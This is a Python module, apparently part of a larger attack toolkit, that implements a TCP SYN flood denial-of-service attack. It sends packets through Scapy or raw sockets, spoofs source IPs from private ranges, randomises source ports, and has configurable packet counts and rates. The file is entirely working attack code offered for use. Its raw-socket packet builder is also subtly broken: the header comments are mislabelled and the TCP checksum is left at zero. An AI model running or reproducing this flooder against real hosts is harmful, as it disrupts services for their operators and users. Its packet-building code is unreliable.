#!/usr/bin/env python3
"""
TCP SYN Flood Attack Module
Sends TCP SYN packets to overwhelm the target with connection requests
"""

import time
import random
import socket
import struct
from typing import Dict, Any
from .base_attack import BaseAttack

try:
    from scapy.all import *
    SCAPY_AVAILABLE = True
except ImportError:
    SCAPY_AVAILABLE = False
    print("Warning: Scapy not available. TCP SYN Flood will use raw sockets.")

class TCPSynFloodAttack(BaseAttack):
    """TCP SYN Flood Attack Implementation"""
    
    def __init__(self):
        super().__init__()
        self.source_ports = list(range(1024, 65535))
        self.source_ips = []
        self._generate_source_ips()
    
    def get_name(self) -> str:
        return "TCP SYN Flood Attack"
    
    def get_description(self) -> str:
        return "Sends TCP SYN packets to overwhelm the target with connection requests"
    
    def get_parameters(self) -> Dict[str, Any]:
        return {
            'packet_count': {
                'type': 'int',
                'default': 10000,
                'min': 1000,
                'max': 100000,
                'description': 'Number of SYN packets to send'
            },
            'packet_rate': {
                'type': 'int',
                'default': 1000,
                'min': 100,
                'max': 10000,
                'description': 'Packets per second'
            },
            'payload_size': {
                'type': 'int',
                'default': 0,
                'min': 0,
                'max': 1400,
                'description': 'Payload size in bytes'
            },
            'use_random_source_ip': {
                'type': 'bool',
                'default': True,
                'description': 'Use random source IP addresses'
            },
            'use_random_source_port': {
                'type': 'bool',
                'default': True,
                'description': 'Use random source ports'
            }
        }
    
    def _generate_source_ips(self):
        """Generate random source IP addresses"""
        # Generate random private IP addresses
        for _ in range(100):
            # Class A private range: 10.0.0.0/8
            ip = f"10.{random.randint(0, 255)}.{random.randint(0, 255)}.{random.randint(0, 255)}"
            self.source_ips.append(ip)
            
            # Class B private range: 172.16.0.0/12
            ip = f"172.{random.randint(16, 31)}.{random.randint(0, 255)}.{random.randint(0, 255)}"
            self.source_ips.append(ip)
            
            # Class C private range: 192.168.0.0/16
            ip = f"192.168.{random.randint(0, 255)}.{random.randint(0, 255)}"
            self.source_ips.append(ip)
    
    def _execute_attack(self) -> None:
        """Execute TCP SYN flood attack"""
        try:
            if not SCAPY_AVAILABLE:
                self._execute_with_raw_sockets()
            else:
                self._execute_with_scapy()
                
        except Exception as e:
            self._add_error(f"TCP SYN flood execution error: {str(e)}")
    
    def _execute_with_scapy(self):
        """Execute attack using Scapy"""
        try:
            # Get parameters
            packet_count = self.params.get('packet_count', 10000)
            packet_rate = self.params.get('packet_rate', 1000)
            payload_size = self.params.get('payload_size', 0)
            use_random_source_ip = self.params.get('use_random_source_ip', True)
            use_random_source_port = self.params.get('use_random_source_port', True)
            
            # Calculate delay between packets
            delay = 1.0 / packet_rate if packet_rate > 0 else 0.001
            
            # Create and send packets
            for i in range(packet_count):
                if not self.is_running:
                    break
                
                # Prepare source IP and port
                if use_random_source_ip:
                    src_ip = random.choice(self.source_ips)
                else:
                    src_ip = self._get_local_ip()
                
                if use_random_source_port:
                    src_port = random.choice(self.source_ports)
                else:
                    src_port = random.randint(1024, 65535)
                
                # Create packet
                if payload_size > 0:
                    payload = Raw(load="A" * payload_size)
                else:
                    payload = None
                
                # Build TCP SYN packet
                packet = IP(src=src_ip, dst=self.target['host']) / \
                        TCP(sport=src_port, dport=self.target['port'], flags="S") / \
                        payload
                
                # Send packet
                send(packet, verbose=False)
                
                # Update statistics
                packet_size = len(packet)
                self._update_stats(packets=1, bytes=packet_size)
                
                # Add delay
                if delay > 0:
                    time.sleep(delay)
                    
        except Exception as e:
            self._add_error(f"Scapy TCP SYN flood error: {str(e)}")
    
    def _execute_with_raw_sockets(self):
        """Execute attack using raw sockets"""
        try:
            # Get parameters
            packet_count = self.params.get('packet_count', 10000)
            packet_rate = self.params.get('packet_rate', 1000)
            payload_size = self.params.get('payload_size', 0)
            use_random_source_ip = self.params.get('use_random_source_ip', True)
            use_random_source_port = self.params.get('use_random_source_port', True)
            
            # Calculate delay between packets
            delay = 1.0 / packet_rate if packet_rate > 0 else 0.001
            
            # Create raw socket
            sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_TCP)
            sock.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
            
            try:
                # Create and send packets
                for i in range(packet_count):
                    if not self.is_running:
                        break
                    
                    # Prepare source IP and port
                    if use_random_source_ip:
                        src_ip = random.choice(self.source_ips)
                    else:
                        src_ip = self._get_local_ip()
                    
                    if use_random_source_port:
                        src_port = random.choice(self.source_ports)
                    else:
                        src_port = random.randint(1024, 65535)
                    
                    # Create packet
                    packet = self._create_tcp_syn_packet(
                        src_ip, src_port, 
                        self.target['host'], self.target['port'],
                        payload_size
                    )
                    
                    # Send packet
                    sock.sendto(packet, (self.target['host'], 0))
                    
                    # Update statistics
                    self._update_stats(packets=1, bytes=len(packet))
                    
                    # Add delay
                    if delay > 0:
                        time.sleep(delay)
                        
            finally:
                sock.close()
                
        except Exception as e:
            self._add_error(f"Raw socket TCP SYN flood error: {str(e)}")
    
    def _create_tcp_syn_packet(self, src_ip: str, src_port: int, 
                              dst_ip: str, dst_port: int, payload_size: int) -> bytes:
        """Create TCP SYN packet manually"""
        # IP header
        ip_header = struct.pack('!BBHHHBBH4s4s',
            69,                     # Version and header length
            0,                      # Type of service
            40 + payload_size,      # Total length
            0,                      # Identification
            0,                      # Flags and fragment offset
            255,                    # Time to live
            6,                      # Protocol (TCP)
            0,                      # Checksum
            socket.inet_aton(src_ip),  # Source IP
            socket.inet_aton(dst_ip)   # Destination IP
        )
        
        # TCP header
        tcp_header = struct.pack('!HHLLBBHHH',
            src_port,               # Source port
            dst_port,               # Destination port
            0,                      # Sequence number
            0,                      # Acknowledgment number
            5 << 4,                 # Data offset and flags (SYN flag)
            2,                      # Window size
            0,                      # Checksum
            0,                      # Urgent pointer
            0                       # Options
        )
        
        # Payload
        payload = b"A" * payload_size if payload_size > 0 else b""
        
        # Combine all parts
        packet = ip_header + tcp_header + payload
        
        # Calculate and set IP checksum
        ip_checksum = self._calculate_checksum(ip_header)
        packet = packet[:10] + struct.pack('!H', ip_checksum) + packet[12:]
        
        return packet
    
    def _calculate_checksum(self, data: bytes) -> int:
        """Calculate IP checksum"""
        if len(data) % 2 == 1:
            data += b'\x00'
        
        checksum = 0
        for i in range(0, len(data), 2):
            checksum += struct.unpack('!H', data[i:i+2])[0]
        
        checksum = (checksum >> 16) + (checksum & 0xffff)
        checksum += checksum >> 16
        return ~checksum & 0xffff
    
    def _get_local_ip(self) -> str:
        """Get local IP address"""
        try:
            # Connect to a remote address to determine local IP
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.connect(("8.8.8.8", 80))
            local_ip = s.getsockname()[0]
            s.close()
            return local_ip
        except:
            return "127.0.0.1"
